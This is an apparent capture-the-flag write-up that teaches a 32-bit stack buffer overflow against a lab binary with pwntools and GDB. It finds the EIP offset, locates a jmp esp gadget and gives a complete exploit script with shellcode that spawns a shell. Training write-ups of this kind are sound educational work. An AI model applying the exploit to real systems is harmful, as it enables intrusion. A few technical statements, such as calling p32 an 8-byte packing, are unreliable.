---
title: Buffer Overflow
date: 2026-12-15
tags:
    - buffer overflow
    - gdb
    - pwntools
    - assembly
thumbnail: "/assets/img/thumbnail/GDB_Archer_Fish_by_Andreas_Arnez.svg.webp"
---
# Introduction
***
**Challenge: The binary from Reversing Introduction, in an in-browser exploit workbench. Take control of its execution and get a shell. Opens after Reversing Introduction.**

# Learning Platform / Tools
***
Similar to the [Reversing Introduction](https://zoigoebel.com/Professional%20Projects/SANS%20Holiday%20Hack%20Challenge%202026/Reversing%20Introduction), we are presented with an interactive platform that gives us access to the following tools and pwntools reference guide:

![tools](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/buffertools.png "Buffer learning platform tools")
![reference](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/pwntoolsreference.png "pwntools reference guide")

Clicking on the "Exploit Editor" tab, we are presented with an online code editor to create a pwntools script:
![code](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/onlinecodeeditorbuffer.png "Online code editor")

**pwntools** is a CTF framework and exploit development library written in Python. You can find additional documentation [here](https://docs.pwntools.com/en/stable/).

# Solutions
***
### Step 1: Identify Architecture
*Before we can exploit a binary, we need to understand what it is to set the correct context. Let's start by identifying the architecture of the binary. The binary in question is at /opt/target_binary. Use the code snippet below in the Exploit tab to load the binary with pwntools and print its architecture.*

We can find the code snippet below Step 1:
![codesnippet](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/codesnippet.png "code snippet")

Lets break this down:
~~~
# import all objects/functions from the pwn module
from pwn import *

# ELF() loads an executable and link format (elf) binary and prints a summary of its architecture 
# and security mitgations
elf = ELF('/opt/target_binary')

~~~

This is the output after clicking "Run Exploit":
![elf](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/elf.png "ELF output")

The 'ELF' function prints out a summary of the architecture of the binary, i38-32-little. The **binary architecture** defines how data is represented, stored, and processed.

Running the code will complete this step.

### Step 2: Connect to the Binary
*Let's start by running the binary and seeing what it outputs. Write a pwntools script in the Exploit tab that starts the process and receives its initial output. Click Run in the Exploit tab to execute your script. What program does this binary claim to be?*

They provide this code snippet as well:
![process](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/processcode.png)

This is the code we have so far:
~~~
# import all objects/functions from the pwn module
from pwn import *

# ELF() loads an executable and link format (elf) binary and prints a summary of its architecture 
# and security mitgations
elf = ELF('/opt/target_binary')

# Start the process and assign it to variable p
p = process('/opt/target_binary')

# recvall will read and return the remaining bytes from the process until end of file (EOF) is reached
print(p.recvall(timeout=2).decode())
~~~

Using the code snippet they provided we are able to start the process and receive the following output:
![processoutput](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/processoutput.png "Output of the process")

It appears to be a hardware diagnostic program.

### Step 3: Navigate to the Vulnerable Function
*The binary has a hidden debug menu. The input check is: (user_input % 42) == 0, so sending 42 unlocks the debug menu. From there, option 2 takes you to the vulnerable func_block_verification function. Use sendline(b'')to send input to the process to navigate through the menu.*

Using the pwntools reference guide and the information given in the prompt we are able to add the following to our code:
~~~
p.sendline(b'42')
~~~
This will send the number 42 to the process followed by a newline. The **b** marks '42' as bytes rather than python string, which is what 'sendline' expects. We place this before the print function as input comes before output. This grants us access to the debug menu:

![debug](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/debugscreenbuffer.png "Debug menu")

### Step 4: Crash the Binary!
*The binary is vulnerable to a stack buffer overflow. Time to overflow the buffer and cause a segmentation fault. The source buffer allows 512 bytes of user input, but the destination buffer inside func_block_verification is only 128 bytes, but strcpy will copy everything you give it. Send 200 'A' bytes and watch it crash. Look for "Segmentation fault" in the exploit output. That means you've overwritten the saved return address on the stack!*

Before we begin, we need to understand what exactly **stack buffer overflow** is. I will be referencing Wikipedia's [Stack buffer overflow](https://en.wikipedia.org/wiki/Stack_buffer_overflow) page.

Firstly, a **stack** is used for static memory allocation. Programs will store the local variables and return addresses on the stack. The stack is normally allocated near the high-address (top) end of address space and will grow downwards. Memory addresses are references to specific physical memory locations. Stacks function on the principle of last in, first out (LIFO). Here is an example of a stack that uses strcpy (much like the one in our binary) before any data is copied:
![Stack](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/Stack_Overflow_2.png "Normal stack")

Memory is not allocated dynamically on the stack, meaning that when we declare a variable, like c[12] in the image above, the program only allocates the fixed space we indicated. So, what happens when we provide more data than allocated?

![Stack4](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/Stack_Overflow_4.png "Stack Overflow")

The data will overwrite local stack data, and in this case that includes the return pointer. If we can overwrite the return pointer, we can cause the program to jump to an address of our choosing to start executing instructions.

Returning to our challenge, if we remember from the Reversing Introduction the vulnerability is located in the debug menu's block verification option due to the strcpy(). So we will add the following to our code:

~~~
from pwn import *
elf = ELF('/opt/target_binary')
p = process('/opt/target_binary')

# 200 A bytes
payload = b'A' * 200

p.sendline(b'42')
# Choosing Block Verification
p.sendline(b'2')

# Execute the payload
p.sendline(payload)

print(p.recvall(timeout=2).decode())
~~~
And, we can see that we caused a segfault, which occurs when a program tries to read/write/run code in a memory location it doesn't have access to, in the output:
![segfault](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/segfault.png "Segmentation fault output")

### Step 5: Attach GDB to See the Registers
*Now confirming the vulnerability, we need to find the exact offset to EIP (the instruction pointer) so we can control it precisely. This is where GDB comes in. Add gdb.attach(p) to your script before sending the payload. The platform will intercept this call and run GDB in batch mode, capturing register state at the crash. A GDB Output panel will appear on the right showing the results. Look at the GDB Output panel. What value is stored in the eip register when it crashes?*

Another name for the return pointer is **EIP**, or the extended instruction pointer. The **EIP** is a CPU register that holds the memory address of the next instruction to be executed. CPU registers also sit near the top of the memory hierarchy and are built directly into the CPU. Using the **GNU Debugger (GDB)**, we can inspect variables and memory when a program crashes. So, to find the location of the EIP pointer in memory we can use GDB to view the memory address of the EIP when the program crashes.

Here is our new code that implements GDB:
~~~
from pwn import *
elf = ELF('/opt/target_binary')
p = process('/opt/target_binary')
# Attaches GDB to the process
gdb.attach(p)

payload = b'A' * 200

p.sendline(b'42')
p.sendline(b'2')
p.sendline(payload)

print(p.recvall(timeout=2).decode())
~~~
We can now see the "GDB Output" window below our "Exploit Output" window, and can see the memory addresses of several different registers:
![GDB](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/GDBoutput1.png "GDB output after payload")

The value of EIP in my example is **0x41414141**.

### Step 6: Find the Exact Offset to EIP
*Instead of 'A' * 200, use pwntools' cyclic(200) to generate a unique De Bruijn pattern. Each 4-byte sequence in the pattern is unique, so you can identify exactly which bytes landed in EIP. In the GDB panel, note the value in eip (the fault address the CPU tried to jump to). Then compute: cyclic_find(0x\<value_in_eip\>). What is the offset? (enter just the number)*

As explained in the prompt for this step, we can use 'cyclic' to generate a pattern where each 4-byte sequence is unique, allowing us to identify which bytes were assigned to the EIP register. The 'cyclic_find' function will calculate the offset (or amount of bytes) to reach the EIP address.

Here is the code block to find the offset:
~~~
from pwn import *
elf = ELF('/opt/target_binary')
p = process('/opt/target_binary')
gdb.attach(p)

# Replace with the cyclic function
payload = cyclic(200)

p.sendline(b'42')
p.sendline(b'2')
p.sendline(payload)

print(p.recvall(timeout=2).decode())
~~~

The value assigned to EIP was **0x6261616b**, and after computing print(cyclic_find(0x6261616b)) we find that the offset is **140**.

### Step 7: Find the Exact Offset to ESP
*We need to put our payload somewhere in memory and then jump to it. A common technique is to jump to the stack, where our input is. To do that, we need to find the offset to ESP (the stack pointer) at the time of the crash. Use the same cyclic pattern and GDB output to find the value in ESP and compute the offset with cyclic_find(). What is the offset to ESP? (enter just the number)*

The extended stack pointer (ESP) holds the memory address of the current top of the stack. When the vulnerable function strcpy finishes, it prepares to return to its caller. The CPU then executes the function epilogue which is a sequence of **assembly** instructions that cleans up the stack frame, restores saved **registers**, and returns control to the caller.

It commonly looks something like this:
~~~
# Frees local stack space and points ESP to the base of the current stack frame (EBP)
mov esp, ebp
# Restore caller's saved frame pointer by poping the 4 bytes of saved EBP off the stack and adds 4 bytes to ESP.
# ESP now points at the saved return address.   
pop ebp
# Pop return address into EIP and adds 4 bytes to ESP again.         
ret            
~~~

Which means that after the vulnerable function finishes, our ESP points to the memory address that follows the overwritten return address.

However, it is much easier to use GDB and the cyclic function to see what the offset to ESP is. Using the same output from earlier, the value assigned to ESP was **0x6261616c**, which is **144**. Be careful as ESP is a stack pointer, which means that it holds memory address on the stack, and not the actual bytes that cyclic produces itself. In order to find the bytes that cyclic produced, we need to take a look at the "Stack Dump" produced by GDB and view the line that matches the stored memory address from ESP.
![stackdump](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/stackdump.png "Stack Dump")

### Step 8: Control EIP -- Own the Return Address
*Controlling EIP means you control where the program will jump after the function returns. This is the core of stack-based exploitation. Now that you know the offset is 140 bytes, you can craft a payload that puts a controlled value directly into EIP. However we need an instruction pointer value to jump to. Find a useful address in the binary that instructs the CPU to jump to the stack (where your payload is). The func_trampoline function has a jmp esp instruction, which is perfect for this. Find its address and submit it as the answer.*

The **jmp esp** instruction commands the program to transfer execution control to the memory address currently stored in the ESP register, so we want to overwrite our EIP/return pointer with a memory address that points to this instruction.

Using the ELF() from earlier, we are able to search through the binary using the following code:
~~~
from pwn import *
elf = ELF('/opt/target_binary')

jmp_esp = next(elf.search(asm('jmp esp')))
print(jmp_esp)
~~~
asm() converts assembly code into raw bytes based on the binary architecture. elf.search() will then search the loaded binary for the specified bytes, and returns a Python generator of the memory addresses of where they appear. next() will then pull the first matching string from the generator. We receive the value of **134517280**, which we will need to convert to hexadecimal. We end up with **0x8049220**.

### Step 9: Craft a Final Exploit Payload
*Now that you know the offset to EIP and have a useful gadget address, craft a final payload that overwrites EIP with the address of jmp esp and then places some shellcode on the stack after it. Use pwntools' asm(shellcraft.sh()) to generate your shellcode. Remember to add p.interactive() at the end of your script when you run your final exploit. If it runs it should spawn a shell (you'll see a new prompt in the output).*

So, the offset to the EIP is 140 bytes. We will add 140 As to the beginning of our payload, followed by the address of jmp esp packed as an 8-byte little-endian to match the architecture of the binary, which will overwrite the EIP pointer. Following this, we will overwrite the ESP pointer with pwntools' asm(shellcraft.sh()) as the ESP pointer offset is 144. Here is the final code block:

~~~
from pwn import *
elf = ELF('/opt/target_binary')
p = process('/opt/target_binary')

gdb.attach(p)

payload = (b'A' * 140) + p32(0x8049220) + asm(shellcraft.sh())

p.sendline(b'42')
p.sendline(b'2')
p.sendline(payload)

p.interactive()
~~~

And with that we have gained shell access:
![shell](/assets/img/SANS%20Holiday%20Hack%20Challenge%202026/shellaccess.png "Shell Access Flag")

**Thanks for reading!**
{: style="text-align: center;"}

Thumbnail:
Original:  Jamie Guinan
Vectorization:  Andreas Arnez, CC BY-SA 3.0 US, via Wikimedia Commons